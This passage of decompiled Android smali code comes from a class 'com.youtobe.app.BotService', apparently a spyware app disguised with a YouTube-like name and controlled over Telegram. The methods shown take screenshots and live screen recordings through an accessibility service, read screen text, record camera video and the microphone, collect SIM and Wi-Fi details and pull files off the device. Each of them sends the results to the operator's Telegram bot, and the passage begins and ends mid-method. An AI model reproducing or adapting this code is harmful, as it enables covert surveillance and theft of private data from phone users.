    const-string v0, "\u274c zip: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method


# virtual methods
.method synthetic lambda$doScreenRecord$30$com-youtobe-app-BotService(II)V
    .registers 14

    .line 3962
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    int-to-long v2, p1

    const-wide/16 v4, 0x3e8

    mul-long/2addr v2, v4

    add-long/2addr v0, v2

    const/4 v2, 0x5

    if-gt p1, v2, :cond_d

    goto :goto_f

    :cond_d
    const-wide/16 v4, 0xbb8

    :goto_f
    const/4 v2, 0x0

    move v3, v2

    .line 3965
    :goto_11
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    cmp-long v6, v6, v0

    if-gez v6, :cond_8b

    iget-boolean v6, p0, Lcom/youtobe/app/BotService;->screenRec:Z

    if-eqz v6, :cond_8b

    iget v6, p0, Lcom/youtobe/app/BotService;->screenSession:I

    if-ne p2, v6, :cond_8b

    .line 3966
    new-instance v6, Ljava/util/concurrent/CountDownLatch;

    const/4 v7, 0x1

    invoke-direct {v6, v7}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V

    .line 3967
    new-array v7, v7, [[B

    .line 3968
    new-instance v8, Lcom/youtobe/app/BotService$37;

    invoke-direct {v8, v7, v6}, Lcom/youtobe/app/BotService$37;-><init>([[BLjava/util/concurrent/CountDownLatch;)V

    invoke-static {v8}, Lcom/youtobe/app/MyAccessibilityService;->takeScreenshot(Lcom/youtobe/app/MyAccessibilityService$ShotCb;)V

    .line 3973
    :try_start_31
    sget-object v8, Ljava/util/concurrent/TimeUnit;->SECONDS:Ljava/util/concurrent/TimeUnit;

    const-wide/16 v9, 0x5

    invoke-virtual {v6, v9, v10, v8}, Ljava/util/concurrent/CountDownLatch;->await(JLjava/util/concurrent/TimeUnit;)Z
    :try_end_38
    .catch Ljava/lang/Exception; {:try_start_31 .. :try_end_38} :catch_38

    .line 3976
    :catch_38
    aget-object v6, v7, v2

    if-eqz v6, :cond_87

    iget-boolean v6, p0, Lcom/youtobe/app/BotService;->screenRec:Z

    if-eqz v6, :cond_87

    iget v6, p0, Lcom/youtobe/app/BotService;->screenSession:I

    if-ne p2, v6, :cond_87

    add-int/lit8 v3, v3, 0x1

    .line 3978
    new-instance v6, Ljava/lang/StringBuilder;

    const-string v8, "\ud83d\udda5 Live "

    invoke-direct {v6, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, "/"

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, "s \u2014 "

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v8, Ljava/text/SimpleDateFormat;

    const-string v9, "hh:mm:ss"

    sget-object v10, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v8, v9, v10}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v9, Ljava/util/Date;

    invoke-direct {v9}, Ljava/util/Date;-><init>()V

    .line 3979
    invoke-virtual {v8, v9}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v6, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    .line 3980
    iget-object v8, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    aget-object v7, v7, v2

    const-string v9, "live.jpg"

    invoke-virtual {v8, v6, v7, v9}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object v6

    if-nez v6, :cond_87

    const-wide/16 v6, 0x7d0

    .line 3983
    :try_start_84
    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    :try_end_87
    .catch Ljava/lang/Exception; {:try_start_84 .. :try_end_87} :catch_87

    .line 3989
    :catch_87
    :cond_87
    :try_start_87
    invoke-static {v4, v5}, Ljava/lang/Thread;->sleep(J)V
    :try_end_8a
    .catch Ljava/lang/Exception; {:try_start_87 .. :try_end_8a} :catch_8b

    goto :goto_11

    .line 3995
    :catch_8b
    :cond_8b
    iget p1, p0, Lcom/youtobe/app/BotService;->screenSession:I

    if-ne p2, p1, :cond_a9

    .line 3996
    iput-boolean v2, p0, Lcom/youtobe/app/BotService;->screenRec:Z

    .line 3997
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "\u2705 Screen record shesh \u2014 total "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p2, " frames pathano holo"

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :cond_a9
    return-void
.end method

.method synthetic lambda$doScreenshot$31$com-youtobe-app-BotService([BLjava/lang/String;)V
    .registers 6

    .line 0
    if-eqz p2, :cond_16

    .line 4075
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4077
    :cond_16
    new-instance p2, Ljava/text/SimpleDateFormat;

    const-string v0, "dd MMM, hh:mm a"

    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {p2, v0, v1}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v0, Ljava/util/Date;

    invoke-direct {v0}, Ljava/util/Date;-><init>()V

    invoke-virtual {p2, v0}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p2

    .line 4078
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcf8 Screenshot \u2014 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    const-string v1, "screen.png"

    invoke-virtual {v0, p2, p1, v1}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_47

    .line 4079
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\u274c Screenshot pathano jay nai"

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :cond_47
    return-void
.end method

.method synthetic lambda$handleUpdate$10$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 2

    .line 1026
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->sendCategory(Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$handleUpdate$11$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 2

    .line 1030
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->switchDevice(Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$handleUpdate$12$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 2

    .line 1034
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->handlePopupCallback(Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$handleUpdate$13$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;J)V
    .registers 5

    .line 1051
    invoke-direct {p0, p1, p2, p3, p4}, Lcom/youtobe/app/BotService;->receiveDocument(Ljava/lang/String;Ljava/lang/String;J)V

    return-void
.end method

.method synthetic lambda$handleUpdate$14$com-youtobe-app-BotService(Ljava/lang/String;JJLjava/lang/String;Z)V
    .registers 8

    .line 1067
    invoke-direct/range {p0 .. p7}, Lcom/youtobe/app/BotService;->playVoiceFromTelegram(Ljava/lang/String;JJLjava/lang/String;Z)V

    return-void
.end method

.method synthetic lambda$handleUpdate$8$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 2

    .line 1015
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->routeCommand(Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$handleUpdate$9$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 5

    .line 1019
    invoke-static {p1}, Lcom/youtobe/app/Relay;->setTarget(Ljava/lang/String;)V

    .line 1020
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83c\udfaf Target: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, "all"

    invoke-virtual {v2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_17

    .line 1021
    const-string p1, "\ud83c\udf10 ALL devices"

    goto :goto_1b

    :cond_17
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    :goto_1b
    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 1020
    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1022
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sendDevices()V

    return-void
.end method

.method synthetic lambda$maybeAnnounceLinkDown$6$com-youtobe-app-BotService(Ljava/lang/String;J)V
    .registers 7

    .line 0
    const-string v0, "\ud83d\udd34 Bot connection DOWN\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcf1 "

    .line 712
    :try_start_2
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 713
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udcf4 Karon: "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udd52 Shuru: "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 715
    invoke-static {p2, p3}, Lcom/youtobe/app/BotService;->fmtClock(J)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\n\u267b\ufe0f Auto-reconnect cholche \u2014 ferot pele abar janabo."

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 712
    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_30
    .catchall {:try_start_2 .. :try_end_30} :catchall_30

    :catchall_30
    return-void
.end method

.method synthetic lambda$onStartCommand$0$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V
    .registers 3

    .line 163
    invoke-direct {p0, p1, p2}, Lcom/youtobe/app/BotService;->handleRelayCommand(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$onStartCommand$1$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V
    .registers 5

    .line 163
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/BotService$14;

    invoke-direct {v1, p0, p1, p2}, Lcom/youtobe/app/BotService$14;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;Ljava/lang/String;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method synthetic lambda$onStartCommand$2$com-youtobe-app-BotService()V
    .registers 4

    .line 0
    const-string v0, "\u267b\ufe0f Bot config reload kora holo\n\ud83d\udcf1 Device: "

    .line 177
    :try_start_2
    iget v1, p0, Lcom/youtobe/app/BotService;->pollGen:I

    invoke-direct {p0, v1}, Lcom/youtobe/app/BotService;->refreshConnectionStatus(I)V

    .line 178
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 179
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udd11 Token: "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 180
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83c\udf10 URL: "

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 181
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 178
    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_38
    .catchall {:try_start_2 .. :try_end_38} :catchall_38

    :catchall_38
    return-void
.end method

.method synthetic lambda$pollLoop$4$com-youtobe-app-BotService(Lorg/json/JSONObject;)V
    .registers 2

    .line 388
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->handleUpdate(Lorg/json/JSONObject;)V

    return-void
.end method

.method synthetic lambda$processCommand$15$com-youtobe-app-BotService(I)V
    .registers 2

    .line 1230
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->recordMic(I)V

    return-void
.end method

.method synthetic lambda$processCommand$16$com-youtobe-app-BotService()V
    .registers 2

    .line 1398
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->simInfo()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$processCommand$17$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V
    .registers 5

    .line 0
    if-eqz p2, :cond_1b

    .line 1527
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c Screen read: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, "\n\n\u2139\ufe0f Accessibility ON ache kina dekhen."

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1531
    :cond_1b
    invoke-virtual {p1}, Ljava/lang/String;->length()I

    move-result p2

    const/16 v0, 0xce4

    if-le p2, v0, :cond_39

    .line 1532
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v1, 0x0

    invoke-virtual {p1, v1, v0}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\u2026 (baki ta kete deya holo)"

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 1534
    :cond_39
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    const-string v0, "\ud83d\udcd6 Screen text:\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$processCommand$18$com-youtobe-app-BotService(Ljava/lang/String;)V
    .registers 3

    .line 0
    const/16 v0, 0xa

    .line 1989
    invoke-virtual {p1, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->downloadFileToTelegram(Ljava/lang/String;)V

    return-void
.end method

.method synthetic lambda$processCommand$19$com-youtobe-app-BotService()V
    .registers 4

    .line 0
    const/high16 v0, 0x10000000

    .line 2022
    :try_start_2
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.settings.panel.action.INTERNET_CONNECTIVITY"

    invoke-direct {v1, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2023
    invoke-virtual {v1, v0}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v1

    .line 2022
    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_10
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_10} :catch_11

    goto :goto_1f

    .line 2026
    :catch_11
    :try_start_11
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.settings.WIFI_SETTINGS"

    invoke-direct {v1, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2027
    invoke-virtual {v1, v0}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object v0

    .line 2026
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_1f
    .catch Ljava/lang/Exception; {:try_start_11 .. :try_end_1f} :catch_1f

    .line 2031
    :catch_1f
    :goto_1f
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->wifiReport()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$recordCamVideo$27$com-youtobe-app-BotService(ZILjava/io/File;Ljava/lang/String;)V
    .registers 9

    .line 0
    const-string v0, "\u274c Video record hoy nai: "

    if-eqz p4, :cond_16

    .line 3811
    :try_start_4
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3814
    :cond_16
    new-instance p4, Ljava/io/FileInputStream;

    invoke-direct {p4, p3}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 3815
    new-instance v0, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 v1, 0x10000

    .line 3816
    new-array v1, v1, [B

    .line 3818
    :goto_24
    invoke-virtual {p4, v1}, Ljava/io/FileInputStream;->read([B)I

    move-result v2

    if-lez v2, :cond_2f

    const/4 v3, 0x0

    invoke-virtual {v0, v1, v3, v2}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_24

    .line 3819
    :cond_2f
    invoke-virtual {p4}, Ljava/io/FileInputStream;->close()V

    .line 3820
    new-instance p4, Ljava/lang/StringBuilder;

    invoke-direct {p4}, Ljava/lang/StringBuilder;-><init>()V

    if-eqz p1, :cond_3c

    const-string p1, "\ud83e\udd33 Front"

    goto :goto_3e

    :cond_3c
    const-string p1, "\ud83d\udcf7 Back"

    :goto_3e
    invoke-virtual {p4, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " camera video \u2014 "

    invoke-virtual {p4, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p4, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, "s"

    invoke-virtual {p4, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 3821
    iget-object p4, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "camera_"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p2, "s.mp4"

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p4, p1, v0, p2}, Lcom/youtobe/app/TelegramBot;->sendDocument(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p1

    if-nez p1, :cond_7b

    .line 3822
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p2, "\u274c Video pathano jay nai"

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 3824
    :cond_7b
    invoke-virtual {p3}, Ljava/io/File;->delete()Z
    :try_end_7e
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_7e} :catch_7f

    return-void

    :catch_7f
    move-exception p1

    .line 3826
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p2, Ljava/lang/StringBuilder;

    const-string p3, "\u274c Video send: "

    invoke-direct {p2, p3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$refreshConnectionStatus$5$com-youtobe-app-BotService()V
    .registers 1

    .line 429
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {p0}, Lcom/youtobe/app/TelegramBot;->setMyCommands()Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$reportReconnect$7$com-youtobe-app-BotService(JJLjava/lang/String;)V
    .registers 9

    .line 0
    const-string v0, "\ud83d\udfe2 Bot abar CONNECTED \u2705\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcf1 "

    .line 733
    :try_start_2
    iget-object v1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 734
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u23f1 Offline chilo: "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 735
    invoke-static {p1, p2}, Lcom/youtobe/app/BotService;->fmtDuration(J)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83d\udd52 "

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 736
    invoke-static {p3, p4}, Lcom/youtobe/app/BotService;->fmtClock(J)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " \u2192 "

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide p1

    invoke-static {p1, p2}, Lcom/youtobe/app/BotService;->fmtClock(J)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83d\udcf4 Karon: "

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz p5, :cond_45

    .line 737
